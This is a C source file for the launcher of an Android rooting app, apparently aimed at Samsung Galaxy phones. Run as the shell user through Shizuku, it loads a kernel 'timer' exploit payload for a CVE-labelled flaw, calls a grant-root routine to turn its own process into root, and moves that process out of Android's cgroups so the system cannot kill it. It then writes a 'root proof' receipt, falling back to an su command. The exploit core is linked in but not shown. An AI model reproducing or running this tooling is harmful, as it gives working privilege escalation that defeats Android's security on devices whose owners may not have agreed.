/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 *
 * Launcher for the app's native library.
 *
 * The Android app cannot run the exploit in its own (untrusted_app) domain:
 * the tracefs leaks require the shell uid.  The UI therefore deploys this
 * launcher plus libmagicroot.so to /data/local/tmp and runs the launcher
 * through Shizuku, i.e. as uid 2000.
 *
 * Modes:
 *   argv[0] == ""          -> the execing timer thread (exit quietly)
 *   argv[1] == "wait"      -> cve98260_wait(), the exec'd cred child
 *   argv[1] == "payload"   -> dlopen the Root My Galaxy SamTimer payload .so
 *                             in a new session with its output in a log file
 *   otherwise              -> cve98260_main(), the exploit or a helper mode
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

extern int cve98260_main(int argc, char **argv);
extern int cve98260_wait(int shell_mode);
extern int cve98260_grant_root(void);

static int valid_token(const char *s)
{
    const unsigned char *p;
    size_t n;

    if (!s || !*s)
        return 0;
    n = strlen(s);
    if (n >= 512)
        return 0;
    for (p = (const unsigned char *)s; *p; p++) {
        if ((*p >= 'a' && *p <= 'z') || (*p >= 'A' && *p <= 'Z') ||
            (*p >= '0' && *p <= '9') || *p == '.' || *p == '_' ||
            *p == '-' || *p == '/')
            continue;
        return 0;
    }
    return 1;
}

static void receipt_log(const char *logpath, const char *msg)
{
    char path[PATH_MAX];
    const char *slash;
    size_t dir_len;
    FILE *f;

    if (!logpath || !*logpath)
        return;
    slash = strrchr(logpath, '/');
    if (!slash)
        return;
    dir_len = (size_t)(slash - logpath);
    if (dir_len + sizeof("/receipt.log") >= sizeof(path))
        return;
    memcpy(path, logpath, dir_len);
    memcpy(path + dir_len, "/receipt.log", sizeof("/receipt.log"));
    f = fopen(path, "a");
    if (!f)
        return;
    fprintf(f, "[receipt] %s\n", msg);
    fclose(f);
}

static int kernelsu_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[512];
    int found = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found;
}

/* Move this root process out of the shell/Shizuku cgroup.  Android kills the
 * whole session cgroup when Shizuku stops during late-load, so the receipt
 * must not depend on staying in it.  Returns the number of cgroups moved. */
static int escape_cgroups(void)
{
    static const char *const paths[] = {
        "/acct/cgroup.procs",
        "/dev/cg2_bpf/cgroup.procs",
        "/sys/fs/cgroup/cgroup.procs",
        "/dev/memcg/apps/cgroup.procs",
        NULL
    };
    char pid[32];
    int n = snprintf(pid, sizeof(pid), "%d", (int)getpid());
    int moved = 0;

    if (n <= 0 || (size_t)n >= sizeof(pid))
        return 0;
    for (int i = 0; paths[i]; i++) {
        int fd = open(paths[i], O_WRONLY | O_CLOEXEC);

        if (fd < 0)
            continue;
        if (write(fd, pid, (size_t)n) == n)
            moved++;
        close(fd);
    }
    return moved;
}

/* Write the app's private receipt directly; used once this parent is root. */
static int write_receipt_file(const char *path, const char *mgr)
{
    char body[256];
    int n, fd;

    if (!valid_token(path) || !valid_token(mgr))
        return -1;
    n = snprintf(body, sizeof(body),
                 "result=done\nmanager=%s\nproof=CVE98260_APP_ROOT_PROOF\n",
                 mgr);
    if (n <= 0 || (size_t)n >= sizeof(body))
        return -1;
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0)
        return -1;
    if (write(fd, body, (size_t)n) != n) {
        close(fd);
        return -1;
    }
    (void)fchmod(fd, 0644);
    close(fd);
    return 0;
}

static int action_late_load_done(const char *path, time_t start_ts)
{
    struct stat st;
    FILE *f;
    char line[512];
    int found = 0;

    if (!path || stat(path, &st) != 0 || st.st_mtime < start_ts - 1)
        return 0;
    f = fopen(path, "r");
    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "outer_rc=", 9)) {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found;
}

/*
 * Fallback: write the app's private receipt with one su call when this parent
 * is not root.  There is no retry loop.
 */
static int write_app_receipt(const char *path, const char *mgr)
{
    char cmd[1400];
    pid_t p;
    int st = 0;
    int n;

    if (!valid_token(path) || !valid_token(mgr))
        return -1;
    n = snprintf(cmd, sizeof(cmd),
                 "printf 'result=done\\nmanager=%s\\nproof=CVE98260_APP_ROOT_PROOF\\n'"
                 " > '%s' && chmod 644 '%s'",
                 mgr, path, path);
    if (n <= 0 || (size_t)n >= sizeof(cmd))
        return -1;
    p = fork();
    if (p < 0)
        return -1;
    if (p == 0) {
        int fd = open("/dev/null", O_RDWR);

        signal(SIGHUP, SIG_IGN);
        signal(SIGPIPE, SIG_IGN);
        if (fd >= 0) {
            (void)dup2(fd, STDIN_FILENO);
            (void)dup2(fd, STDOUT_FILENO);
            (void)dup2(fd, STDERR_FILENO);
            if (fd > STDERR_FILENO)
                close(fd);
        }
        execlp("su", "su", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    while (waitpid(p, &st, 0) < 0) {
        if (errno != EINTR)
            return -1;
    }
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

/*
 * Run the Root My Galaxy SamTimer app payload.  The payload constructor runs
 * the timer exploit, stages libtimer.so/uhexec/umh_action.sh under
 * /data/local/tmp/w, waits for the KernelSU module, and calls _exit(1) on
 * failure.  Give it its own session and log file so the parked timer process
 * survives the Shizuku shell.
 */
static int payload_mode(const char *so, const char *pkg, const char *logpath)
{
    pid_t pid;
    int fd;
    const char *receipt;
    const char *flavor;
    time_t start_ts;
    int child_done = 0, child_status = 1;
    int live_logged = 0, ready_logged = 0, receipt_attempted = 0;
    int root_tried = 0;
    int wait_after_child_ms = 0;

    if (!so || !*so || !logpath || !*logpath)
        return 2;
    start_ts = time(NULL);
    receipt_log(logpath, "launcher_start");
    if (pkg && *pkg)
        setenv("CVE98260_KSU_PACKAGE", pkg, 1);
    signal(SIGHUP, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    /* Leave Shizuku's session in the parent so the one receipt write can
     * finish after Shizuku stops; the payload child also gets its own. */
    (void)setsid();
    receipt = getenv("CVE_RECEIPT_FILE");
    flavor = getenv("CVE_98260_FLAVOR");
    /* OneSU waits for its manager restart in run.sh; run.sh writes the
     * receipt only after wait_onesu_late_load and su verification succeed. */
    if (flavor && !strcmp(flavor, "onesu"))
        receipt = NULL;
    if (receipt && (!*receipt || !pkg || !*pkg || !valid_token(receipt)))
        receipt = NULL;

    pid = fork();
    if (pid < 0) {
        fprintf(stderr, "fork: %s\n", strerror(errno));
        return 1;
    }
    if (pid == 0) {
        void *h;

        (void)setsid();
        fd = open(logpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd < 0)
            _exit(121);
        (void)dup2(fd, STDOUT_FILENO);
        (void)dup2(fd, STDERR_FILENO);
        if (fd > STDERR_FILENO)
            close(fd);
        setvbuf(stdout, NULL, _IONBF, 0);
        setvbuf(stderr, NULL, _IONBF, 0);
        h = dlopen(so, RTLD_NOW | RTLD_LOCAL);
        if (!h) {
            dprintf(STDOUT_FILENO, "[loader] dlopen %s failed: %s\n",
                    so, dlerror());
            _exit(120);
        }
        dprintf(STDOUT_FILENO, "[loader] payload returned\n");
        _exit(0);
    }

    printf("payload_pid=%d\n", (int)pid);
    fflush(stdout);
    for (;;) {
        if (!child_done) {
            int st = 0;
            pid_t w = waitpid(pid, &st, WNOHANG);

            if (w == pid) {
                child_done = 1;
                if (WIFEXITED(st))
                    child_status = WEXITSTATUS(st);
                else if (WIFSIGNALED(st))
                    child_status = 128 + WTERMSIG(st);
                else
                    child_status = 1;
            } else if (w < 0 && errno != EINTR) {
                return 1;
            }
        }
        if (receipt && !receipt_attempted) {
            int live = kernelsu_live();

            if (live && !live_logged) {
                live_logged = 1;
                receipt_log(logpath, "module_live");
            }
            if (live && !root_tried) {
                char msg[64];

                root_tried = 1;
                if (cve98260_grant_root() == 0 && geteuid() == 0) {
                    /* GRANT_ROOT made this parent root.  Leave the Shizuku
                     * cgroup now so late-load cannot kill it before the
                     * marker appears, then write the receipt without su. */
                    snprintf(msg, sizeof(msg), "root cgroup_escape=%d",
                             escape_cgroups());
                    receipt_log(logpath, msg);
                } else {
                    receipt_log(logpath, "root failed");
                }
            }
            if (live && action_late_load_done("/data/local/tmp/w/umh-action.log",
                                              start_ts)) {
                int wr;

                if (!ready_logged) {
                    ready_logged = 1;
                    receipt_log(logpath, "late_load_ready");
                }
                receipt_attempted = 1;
                wr = geteuid() == 0
                        ? write_receipt_file(receipt, pkg)
                        : write_app_receipt(receipt, pkg);
                if (wr == 0)
                    receipt_log(logpath, "receipt_written");
                else
                    receipt_log(logpath, "receipt_failed");
                if (!child_done)
                    return 0;
            }
        }
        if (child_done) {
            if (!receipt || receipt_attempted || wait_after_child_ms >= 12000)
                return child_status;
            wait_after_child_ms += 250;
        }
        usleep(250000);
    }
}

int main(int argc, char **argv)
{
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        return 42;
    if (argc >= 5 && argv[1] && !strcmp(argv[1], "payload"))
        return payload_mode(argv[2], argv[3], argv[4]);
    if (argc > 1 && argv[1] && !strcmp(argv[1], "wait"))
        return cve98260_wait(argc > 2 && argv[2] && !strcmp(argv[2], "shell"));
    /* Helper modes (ksugrant, --check, ...) are linked in directly. */
    return cve98260_main(argc, argv);
}
